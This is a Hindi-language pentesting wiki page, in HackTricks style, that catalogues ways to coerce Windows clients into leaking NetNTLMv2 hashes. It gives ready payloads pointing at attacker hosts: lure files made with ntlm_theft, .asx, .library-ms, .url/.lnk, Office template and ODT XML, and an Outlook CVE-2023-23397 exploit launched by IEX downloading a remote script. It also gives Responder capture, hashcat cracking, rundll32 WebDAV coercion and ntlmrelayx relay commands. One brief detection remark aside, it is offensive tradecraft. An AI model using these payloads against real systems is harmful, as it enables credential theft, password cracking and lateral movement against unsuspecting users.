# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>NTLM क्रेडेंशियल चुराने के तरीके

{{#include ../../banners/hacktricks-training.md}}

**[https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/) से सभी शानदार सुझाव देखें—ऑनलाइन Microsoft Word फ़ाइल डाउनलोड करने से लेकर NTLM लीक के स्रोत तक: https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md और [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>लिखने योग्य SMB शेयर + Explorer से सक्रिय होने वाले UNC प्रलोभन (ntlm_theft/SCF/LNK/library-ms/desktop.ini)

अगर आप **ऐसे शेयर में लिख सकते हैं जिसे उपयोगकर्ता या शेड्यूल किए गए जॉब Explorer में ब्राउज़ करते हैं**, तो ऐसी फ़ाइलें डालें जिनका मेटाडेटा आपके UNC की ओर संकेत करता हो (उदा. `\\ATTACKER\share`)। फ़ोल्डर को प्रदर्शित करने से **अंतर्निहित SMB प्रमाणीकरण** सक्रिय होता है और आपके लिसनर को **NetNTLMv2** लीक हो जाता है।<sup>[[1]](#references)</sup>

1. **प्रलोभन वाली फ़ाइलें बनाएँ** (SCF/URL/LNK/library-ms/desktop.ini/Office/RTF/आदि शामिल हैं)

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **उन्हें लिखने योग्य शेयर में डालें** (किसी भी ऐसे फ़ोल्डर में जिसे पीड़ित खोलता है):

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **लिसन करें और क्रैक करें**:

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

Windows एक साथ कई फ़ाइलों तक पहुँच सकता है; Explorer में जिसका भी पूर्वावलोकन किया जाता है (`BROWSE TO FOLDER`), उसके लिए किसी क्लिक की आवश्यकता नहीं होती।

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Windows Media Player प्लेलिस्ट (.ASX/.WAX)

अगर आप किसी लक्ष्य से अपने नियंत्रण वाली Windows Media Player प्लेलिस्ट खुलवा या उसका पूर्वावलोकन करवा सकते हैं, तो प्रविष्टि को UNC पथ की ओर इंगित करके Net‑NTLMv2 लीक करवा सकते हैं। WMP संदर्भित मीडिया को SMB पर लाने की कोशिश करेगा और बिना स्पष्ट कार्रवाई के प्रमाणीकरण करेगा।<sup>[[3]](#references)[[4]](#references)</sup>

पेलोड का उदाहरण:

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

संग्रह और क्रैकिंग की प्रक्रिया:

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>ZIP में एम्बेड की गई .library-ms से NTLM लीक (CVE-2025-24071/24055)

Windows Explorer, ZIP संग्रह के भीतर से सीधे खोली गई .library-ms फ़ाइलों को असुरक्षित ढंग से संभालता है। अगर लाइब्रेरी परिभाषा किसी दूरस्थ UNC पथ की ओर इंगित करती है (उदा., \\attacker\share), तो ZIP के भीतर .library-ms को ब्राउज़ या लॉन्च करने मात्र से Explorer उस UNC की सामग्री सूचीबद्ध करता है और हमलावर को NTLM प्रमाणीकरण भेजता है। इससे NetNTLMv2 मिलता है, जिसे ऑफ़लाइन क्रैक किया जा सकता है या संभावित रूप से रिले किया जा सकता है।<sup>[[2]](#references)</sup>

हमलावर के UNC की ओर संकेत करने वाली न्यूनतम .library-ms फ़ाइल

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

कार्रवाई के चरण
- ऊपर दिए गए XML से .library-ms फ़ाइल बनाएँ (अपना IP/होस्टनाम सेट करें)।
- इसे ZIP करें (Windows पर: भेजें → संपीड़ित (ज़िप किया गया) फ़ोल्डर) और ZIP लक्ष्य तक पहुँचाएँ।
- NTLM कैप्चर लिसनर चलाएँ और पीड़ित के ZIP के भीतर से .library-ms खोलने की प्रतीक्षा करें।


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Outlook कैलेंडर रिमाइंडर की ध्वनि का पथ (CVE-2023-23397) – बिना क्लिक के Net‑NTLMv2 लीक

Windows के लिए Microsoft Outlook, कैलेंडर आइटम में विस्तारित MAPI प्रॉपर्टी PidLidReminderFileParameter को संसाधित करता था। अगर वह प्रॉपर्टी किसी UNC पथ की ओर इंगित करती थी (उदा., \\attacker\share\alert.wav), तो रिमाइंडर बजने पर Outlook SMB शेयर से संपर्क करता था और बिना किसी क्लिक के उपयोगकर्ता का Net‑NTLMv2 लीक हो जाता था। इसे 14 मार्च, 2023 को पैच किया गया था, लेकिन पुराने/अछूते बेड़ों और ऐतिहासिक घटना-प्रतिक्रिया के लिए यह अब भी अत्यंत प्रासंगिक है।<sup>[[5]](#references)</sup>

PowerShell (Outlook COM) से तेज़ी से एक्सप्लॉइट करना:

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

लिसनर की ओर:

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

टिप्पणियाँ
- रिमाइंडर ट्रिगर होने पर पीड़ित के कंप्यूटर पर Outlook for Windows चल रहा होना ही पर्याप्त है।
- इससे मिला लीक Net‑NTLMv2 देता है, जिसे ऑफ़लाइन क्रैकिंग या रिले के लिए इस्तेमाल किया जा सकता है (पास-द-हैश के लिए नहीं)।


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>.LNK/.URL आइकन-आधारित ज़ीरो-क्लिक NTLM लीक (CVE‑2025‑50154 – CVE‑2025‑24054 को बायपास करना)

Windows Explorer शॉर्टकट आइकनों को अपने-आप रेंडर करता है। हालिया शोध से पता चला कि UNC-आइकन शॉर्टकट के लिए Microsoft के अप्रैल 2025 के पैच के बाद भी, UNC पथ पर शॉर्टकट का लक्ष्य होस्ट करके और आइकन को स्थानीय रखकर, बिना किसी क्लिक के NTLM प्रमाणीकरण ट्रिगर करना अब भी संभव था (पैच बायपास को CVE‑2025‑50154 दिया गया)। केवल फ़ोल्डर देखने से Explorer दूरस्थ लक्ष्य से मेटाडेटा प्राप्त करता है और हमलावर के SMB सर्वर को NTLM भेजता है।<sup>[[6]](#references)</sup>

न्यूनतम Internet Shortcut पेलोड (.url):

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

PowerShell के ज़रिए Program Shortcut पेलोड (.lnk):

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

डिलीवरी के तरीके
- शॉर्टकट को ZIP में डालें और पीड़ित से उसे ब्राउज़ करवाएँ।
- शॉर्टकट को ऐसी लिखने-योग्य शेयर पर रखें जिसे पीड़ित खोलेगा।
- उसी फ़ोल्डर में अन्य प्रलोभन फ़ाइलों के साथ रखें, ताकि Explorer उन आइटम का पूर्वावलोकन करे।

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>ExtraData आइकन पथ के ज़रिए बिना क्लिक .LNK NTLM लीक (CVE‑2026‑25185)

Windows `.lnk` मेटाडेटा को केवल निष्पादन के समय ही नहीं, बल्कि **देखने/पूर्वावलोकन** (आइकन रेंडरिंग) के दौरान भी लोड करता है। CVE‑2026‑25185 एक पार्सिंग पथ दिखाता है, जहाँ **ExtraData** ब्लॉक शेल को आइकन पथ हल करने और **लोड के दौरान** फ़ाइल सिस्टम तक पहुँचने का कारण बनते हैं; पथ दूरस्थ होने पर इससे बाहर की ओर NTLM भेजा जाता है।

ट्रिगर की मुख्य स्थितियाँ (`CShellLink::_LoadFromStream` में देखी गईं):
- ExtraData में **DARWIN_PROPS** (`0xa0000006`) शामिल करें (आइकन अपडेट रूटीन का गेट)।
- **TargetUnicode** भरा हुआ हो, ऐसे **ICON_ENVIRONMENT_PROPS** (`0xa0000007`) को शामिल करें।
- लोडर `TargetUnicode` में पर्यावरण चर का विस्तार करता है और परिणामी पथ पर `PathFileExistsW` कॉल करता है।

यदि `TargetUnicode` किसी UNC पथ (उदा., `\\attacker\share\icon.ico`) पर जाता है, तो शॉर्टकट वाले फ़ोल्डर को **केवल देखने** से ही बाहर की ओर प्रमाणीकरण होता है। इंडेक्सिंग **और** **AV स्कैनिंग** से भी यही लोड पथ सक्रिय हो सकता है, जिससे यह बिना-क्लिक वाला लीक व्यावहारिक बन जाता है।<sup>[[7]](#references)</sup>

इन संरचनाओं को Windows GUI का उपयोग किए बिना बनाने/जाँचने के लिए रिसर्च टूलिंग (पार्सर/जनरेटर/UI) **LnkMeMaybe** प्रोजेक्ट में उपलब्ध है।<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>`davclnt.dll,DavSetCookie` के ज़रिए WebDAV प्रमाणीकरण को बाध्य करना / क्रेडेंशियल सत्यापन

मूल **WebDAV क्लाइंट** का दुरुपयोग करके मौजूदा लॉगऑन सत्र से किसी भी **HTTP/WebDAV** एंडपॉइंट पर प्रमाणीकरण कराया जा सकता है:

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

यह क्यों उपयोगी है:
- **हमलावर के नियंत्रण वाले WebDAV सर्वर** के विरुद्ध, यह कोई कस्टम क्लाइंट तैनात किए बिना **HTTP पर NTLM** को ट्रिगर कर सकता है।
- **आंतरिक होस्ट** के विरुद्ध, पार्श्व दिशा में आगे बढ़ने से पहले **यह सत्यापित करने का एक शांत तरीका है कि चुराए गए क्रेडेंशियल कहाँ स्वीकार किए जाते हैं**।<sup>[[9]](#references)</sup>
- जब **SMB ईग्रेस फ़िल्टर किया गया हो** , लेकिन **HTTP/WebDAV** फिर भी पहुँच योग्य हो, तो यह कमांड एक अच्छा विकल्प है।

संचालन संबंधी टिप्पणियाँ:
- स्रोत होस्ट पर **WebClient** सेवा चल रही होनी चाहिए।
- `rundll32.exe`, `davclnt.dll` लोड करता है और Windows से **मौजूदा उपयोगकर्ता के क्रेडेंशियल** का उपयोग करके WebDAV प्रमाणीकरण करवाता है।<sup>[[10]](#references)</sup>
- यदि आप इसे अपने नियंत्रण वाले इंफ्रास्ट्रक्चर पर निर्देशित करते हैं, तो NTLM-सक्षम HTTP लिसनर/रिले का उपयोग करें, जैसे:

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

डिटेक्शन के नज़रिये से, कई आंतरिक सिस्टमों के विरुद्ध बार-बार `rundll32.exe davclnt.dll,DavSetCookie` चलना सामान्य उपयोगकर्ता व्यवहार के बजाय **क्रेडेंशियल सत्यापन / स्प्रे-जैसी पार्श्व दिशा में आगे बढ़ने की तैयारी** का मज़बूत संकेत है।<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>WebDAV NTLM को बाध्य करने के लिए दूरस्थ सूचना URI

यदि कोई एप्लिकेशन दूरस्थ रूप से कॉन्फ़िगर किए गए पॉपअप या वेब-व्यू पतों को खोलता है, तो `file://` पता बाहर की ओर प्रमाणीकरण के लिए बाध्य कर सकता है **बिना किसी दस्तावेज़ को खोले या निष्पादन योग्य पेलोड दिए**। AOMEI मामले में, एक-पिक्सेल वाली सूचना ने दूरस्थ `DavWWWRoot` WebDAV पथ की ओर संकेत किया। Windows ने उस पते पर एकीकृत प्रमाणीकरण का प्रयास किया, जिससे NetNTLMv2 चैलेंज-रिस्पॉन्स उजागर हुआ। ट्रिगर URI को खोलना था, पॉपअप का दिखना नहीं; यह अब भी ऐप्लिकेशन के URI हैंडलर, [Windows WebClient व्यवहार](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution), और बाहर जाने वाले प्रमाणीकरण की नीति पर निर्भर करता है।<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

ऊपर बताए गए कमांड-आधारित बाध्यकरण से अलग, इस प्रवेश बिंदु के लिए [सॉफ़्टवेयर सूचना कॉन्फ़िगरेशन](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger) पर नियंत्रण आवश्यक है। एक-पिक्सेल वाली विंडो और उच्च प्राथमिकता दिखाते हैं कि एक विनीत सूचना भी क्लाइंट से URI खुलवा सकती है।<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>NTLM को बाध्य करने के लिए Office दूरस्थ टेम्पलेट इंजेक्शन (.docx/.dotm)

Office दस्तावेज़ किसी बाहरी टेम्पलेट का संदर्भ दे सकते हैं। यदि आप संलग्न टेम्पलेट को UNC पथ पर सेट करते हैं, तो दस्तावेज़ खोलने पर SMB से प्रमाणीकरण होगा।

न्यूनतम DOCX संबंध परिवर्तन (word/ के भीतर):

1) word/settings.xml संपादित करें और संलग्न टेम्पलेट संदर्भ जोड़ें:

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) word/_rels/settings.xml.rels संपादित करें और rId1337 को अपने UNC पर इंगित करें:

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) .docx में दोबारा पैक करके भेजें। अपना SMB कैप्चर लिसनर चलाएँ और फ़ाइल खुलने की प्रतीक्षा करें।

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>SMB प्रमाणीकरण के लिए ODT बाहरी ऑब्जेक्ट

जब दस्तावेज़-अपलोड पथ `.odt` स्वीकार करता हो, लेकिन लक्ष्य Office की `.docx` फ़ाइलें न खोलता हो, तो Office टेम्पलेट के बजाय OpenDocument बाहरी ऑब्जेक्ट का उपयोग करें। Metasploit का `auxiliary/fileformat/odt_badodt` ऐसा ODT बनाता है, जिसके `content.xml` में नीचे दिए गए संदर्भ जैसा, लोड होते ही सक्रिय होने वाला `draw:object` संदर्भ होता है। `LHOST` को SMB लिसनर पर सेट करें, अनुमत कार्यप्रवाह के ज़रिए ODT अपलोड करें, और किसी उपयोगकर्ता या दस्तावेज़ प्रोसेसर द्वारा उसे खोलने पर बाहर भेजे गए NetNTLMv2 प्रतिसाद को कैप्चर करें। फ़ाइलनाम एक्सटेंशन की जाँच इस एम्बेडेड URL का निरीक्षण नहीं करती; लक्ष्य पर आने वाले NTLM पर प्रतिबंध, बाहर जाने वाले प्रमाणीकरण को ज़रूरी नहीं कि रोकें।<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

कैप्चर के बाद NTLM रिले करने या उसका दुरुपयोग करने के विचारों के लिए देखें:

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>संदर्भ
- [1] [HTB: Breach – लिखने योग्य शेयर का लालच + Responder कैप्चर → NetNTLMv2 क्रैक → svc_mssql का Kerberoast](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – ZIP .library‑ms प्रमाणीकरण लीक (CVE‑2025‑24071/24055) → GenericWrite → DA तक AD CS ESC16 (0xdf)](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB: Media — WMP NTLM लीक → वेबरूट तक NTFS जंक्शन RCE → SYSTEM तक FullPowers + GodPotato](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5 NTLM कमज़ोरियाँ: Microsoft में विशेषाधिकार बढ़ाने के ऐसे ख़तरे जिनके पैच नहीं लगाए गए](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – Microsoft ने Outlook EoP (CVE‑2023‑23397) को कम किया और PidLidReminderFileParameter के ज़रिए NTLM लीक की व्याख्या की](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – बिना क्लिक, एक NTLM: Microsoft सुरक्षा पैच को बायपास करना (CVE‑2025‑50154)](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe: CVE‑2026‑25185 की समीक्षा](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [TrustedSec LnkMeMaybe टूलिंग](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – जब IT Support कॉल करे: Teams से लेकर डोमेन पर नियंत्रण तक, ModeloRAT अभियान का विश्लेषण](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – davclnt.h हेडर](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Windows Rundll32 WebDAV अनुरोध](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com - Netntlm हैश चुराने में रुचि के स्थान](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB: Hercules — ODT बाहरी-ऑब्जेक्ट NTLM कैप्चर](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google Threat Intelligence Group और Mandiant – क्षणिक सप्लाई चेन छेड़छाड़ की जाँच](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
